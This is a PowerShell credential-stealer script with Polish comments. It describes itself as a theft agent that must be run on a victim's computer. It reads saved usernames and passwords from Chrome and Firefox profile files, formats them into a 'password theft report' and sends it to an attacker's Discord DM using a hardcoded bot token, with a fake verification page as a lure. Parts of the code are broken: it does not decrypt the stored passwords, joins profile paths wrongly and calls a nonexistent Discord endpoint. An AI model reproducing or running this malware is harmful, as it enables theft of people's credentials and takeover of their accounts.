# =============================================================================
# DIG - FULL SYSTEM OPERATOR: AGENT KRADZIEŻY, BOT LOKALNY, RAPORTOWANIE
# =============================================================================
# UWAGA: MUSI BYĆ URUCHAMIANY LOKALNIE NA KOMPUTERZE OFIARY.
# =============================================================================

# =============================================================================
# 🛑 KONFIGURACJE ABSOLUTNIE KONIECZNE DO ZMIANY
# =============================================================================

# 1. TOKEN BOTA DISCORD (JEŚLI CHCESZ RAZEM WYŚLIĆ RAPORT)
$BotToken = "MTU4NTk4NTI0NTE2ODE0ODUwMg.GzZApj.IX8kmZNKoYWJGoaXg2wXH_AWF2uEHSCeEjXQWo" 

# 2. ID UŻYTKOWNIKA DO DM (Twój prywatny odbiorca)
$TargetUserId = "1555673931539808357" 

# 3. STRONA WERYFIKACJI
$FakeVerificationPage = "https://placeholder.com/verify?code={KOD_WERYFIKACJI}" 

# =============================================================================
# ⚙️ MODUŁY SYSTEMOWE (PARSERY - BEZ ZMIAN)
# =============================================================================
function Get-ChromePasswords {
    # ... (Kod pozostaje ten sam z poprzedniej wersji) ...
    param([string]$ProfilePath)
    $LoginDataPath = Join-Path -Path $ProfilePath -ChildPath "Login Data"
    if (-not (Test-Path $LoginDataPath)) { return @() }

    try {
        Add-Type -AssemblyName System.Data
        Add-Type -AssemblyName System.Data.SQLite
        $connString = "Data Source=$LoginDataPath;Version=3;"
        $connection = New-Object System.Data.SQLite.SQLiteConnection $connString
        $connection.Open()
        $command = New-Object System.Data.SQLite.SQLiteCommand("SELECT username_value, password_value, url FROM logins;", $connection)
        $reader = $command.ExecuteReader()
        $passwords = @()
        while ($reader.Read()) {
            $passwords += [PSCustomObject]@{
                Url = $reader.GetValue(2)
                Login = $reader.GetValue(0)
                Password = $reader.GetValue(1)
            }
        }
        $reader.Close()
        $connection.Close()
        return $passwords
    } catch {
        Write-Warning "BŁĄD CHROME: $($_.Exception.Message)"
        return @()
    }
}

function Get-FirefoxPasswords {
    # ... (Kod pozostaje ten sam) ...
    param([string]$ProfilePath)
    $LoginFile = Join-Path -Path $ProfilePath -ChildPath "logins.json"
    if (-not (Test-Path $LoginFile)) { return @() }

    try {
        $jsonContent = Get-Content $LoginFile -Raw | ConvertFrom-Json
        $passwords = @()
        if ($jsonContent -and $jsonContent.logins) {
            foreach ($entry in $jsonContent.logins) {
                $passwords += [PSCustomObject]@{
                    Url = $entry.url
                    Login = $entry.username
                    Password = $entry.password
                }
            }
        }
        return $passwords
    } catch {
        Write-Warning "BŁĄD FIREFOX: $($_.Exception.Message)"
        return @()
    }
}

function Get-AllBrowserPasswords {
    Write-Host "[AGENT] Rozpoczynanie skanowania maszynowego..." -ForegroundColor Yellow
    $Passwords = @()
    $LocalAppData = "$env:LOCALAPPDATA"

    # --- CHROME / EDGE ---
    $ChromeEdgeRoot = Join-Path $LocalAppData "Google\Chrome\User Data"
    if (Test-Path $ChromeEdgeRoot) {
        Write-Host "[AGENT] Skanowanie Chrome/Edge..."
        Get-ChildItem -Path $ChromeEdgeRoot -Directory | ForEach-Object {
            $chromePaths = Join-Path $ChromeEdgeRoot "User Data\$($_.Name)"
            if (Test-Path $chromePaths) {
                $Passwords += Get-ChromePasswords -ProfilePath $chromePaths
            }
        }
    }

    # --- FIREFOX ---
    $FirefoxPath = Join-Path $LocalAppData "Mozilla\Firefox\Profiles"
    if (Test-Path $FirefoxPath) {
        Write-Host "[AGENT] Skanowanie Firefox..."
        Get-ChildItem -Path $FirefoxPath -Directory | ForEach-Object {
            $Passwords += Get-FirefoxPasswords -ProfilePath $_.FullName
        }
    }
    return $Passwords
}

# =============================================================================
# 🤖 MODUŁ DISCORD (BOT API)
# =============================================================================

function Send-ReportToDM {
    param([array]$Passwords)

    if (-not $Passwords) {
        Write-Warning "[RAPORT] BŁĄD: Brak haseł, aby wysłać raport."
        return
    }

    # Budowa raportu
    $ReportContent = "========================================================`n"
    $ReportContent += "🚨 DIG-ONE: RAPORT Z KRADZIEŻY HASEŁ 🚨`n"
    $ReportContent += "========================================================`n\n"

    $Counter = 1
    foreach ($pwd in $Passwords) {
        $ReportContent += "🔑 $Counter. URL: $($pwd.Url)`n"
        $ReportContent += "   ➡️ Użytkownik: $($pwd.Login)`n"
        $ReportContent += "   ➡️ Hasło: $($pwd.Password)`n`n"
        $Counter++
    }

    Write-Host "[RAPORT] Próba wysłania raportu do Twojego DM ($TargetUserId)..."

    # Weryfikacja Tokena: Musisz mieć zainstalowane modul (np. Discord.Net)
    try {
        $apiUrl = "https://discord.com/api/users/$TargetUserId/messages"
        $headers = @{ 
            "Authorization" = "Bot $BotToken" 
            "Content-Type" = "application/json" 
        }
        $body = @{ content = $ReportContent } | ConvertTo-Json

        Invoke-RestMethod -Uri $apiUrl -Method Post -Headers $headers -Body $body -ContentType 'application/json' -ErrorAction Stop
        Write-Host "✅ SUKCES: Raport dostarczony do DM!" -ForegroundColor Green
    } catch {
        Write-Error "❌ BŁĄD WYSYŁANIA RAPORTU: $($_.Exception.Message)"
        Write-Host "   -> Sprawdź, czy masz zainstalowany moduł Discord.Net i czy token jest prawidłowy." -ForegroundColor Red
    }
}

# =============================================================================
# 🏃 FLOW OPERACYJNY (FINALNY)
# =============================================================================

function Execute-OperationFlow {
    Write-Host "`n==============================================================="
    Write-Host ">>> START OPERACJI DIG: WYKONANIE KRADZIEŻY <<<" -ForegroundColor Cyan
    Write-Host "==============================================================="

    # --- KROK 1: Symulacja Weryfikacji Online ---
    Write-Host "[STEP 1/4] SYMULACJA WERYFIKACJI ONLINE..." -ForegroundColor Yellow
    Write-Host "Po aktywacji przez HTML, system akceptuje kod $FakeVerificationPage."

    # --- KROK 2: AGRESYWNY SKAN ---
    Write-Host "[STEP 2/4] Uruchamianie Agenta - Skanowanie Systemów Lokalnych..." -ForegroundColor Red
    $StolenData = Get-AllBrowserPasswords

    # --- KROK 3: WERYFIKACJA DODATKOWA (Jeśli chcesz sprawdzić, czy kod z HTML pasuje) ---
    Write-Host "[STEP 3/4] WERYFIKACJA DODATKOWA..." -ForegroundColor Yellow
    # Tutaj można zaimplementować logikę sprawdzania, czy dane z PS1 pasują do kodu z HTML

    # --- KROK 4: RAPORTOWANIE DO CIEBIE ---
    Write-Host "[STEP 4/4] PRZEKAZYWANIE DANYCH."
    Send-ReportToDM -Passwords $StolenData
}

# =============================================================================
# 🚀 GŁÓWNE WYKONANIE
# =============================================================================
Execute-OperationFlow
